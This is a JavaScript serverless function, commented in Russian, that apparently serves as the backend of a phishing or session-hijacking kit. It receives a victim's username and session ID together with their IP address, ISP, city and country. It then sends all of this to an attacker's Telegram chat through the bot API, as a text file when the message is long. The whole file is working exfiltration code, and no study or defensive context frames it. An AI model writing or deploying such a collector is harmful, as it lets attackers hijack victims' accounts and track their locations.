const fetch = require('node-fetch');

exports.handler = async (event, context) => {
  if (event.httpMethod !== 'POST') {
    return { statusCode: 405, body: 'Only POST' };
  }

  try {
    const { username, sessionId, lang, locationData } = JSON.parse(event.body || '{}');

    // Токен из env vars (скрыт!)
    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (!BOT_TOKEN || !CHAT_ID) {
      return { statusCode: 500, body: 'Config error' };
    }

    // Сообщение как раньше
    let message = `🎯 New Submission (${lang})\n\n` +
                  `👤 Username: ${username}\n` +
                  `🔑 Session ID: ${sessionId}\n\n` +
                  `📍 Location Info:\n` +
                  `${locationData.flag || '🏳️'} Country: ${locationData.country || 'Unknown'}\n` +
                  `🏙️ City: ${locationData.city || 'Unknown'}, ${locationData.region || 'Unknown'}\n` +
                  `🌐 IP: ${locationData.ip || 'Unknown'}\n` +
                  `🔌 ISP: ${locationData.isp || 'Unknown'}`;

    // Если длинное — отправь как документ (как в оригинале)
    if (message.length > 4000) {
      const blob = new Blob([message], { type: 'text/plain' });
      const formData = new FormData();
      formData.append('chat_id', CHAT_ID);
      formData.append('document', blob, `submission_${Date.now()}.txt`);
      formData.append('caption', `${locationData.flag || '🏳️'} New Submission\n👤 ${username}\n🌐 ${locationData.ip || 'Unknown'} (${locationData.country || 'Unknown'})`);

      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`, {
        method: 'POST',
        body: formData
      });
    } else {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: CHAT_ID, text: message })
      });
    }

    return { statusCode: 200, body: JSON.stringify({ success: true }) };
  } catch (error) {
    console.error('TG error:', error);
    return { statusCode: 500, body: JSON.stringify({ error: 'Failed' }) };
  }
};
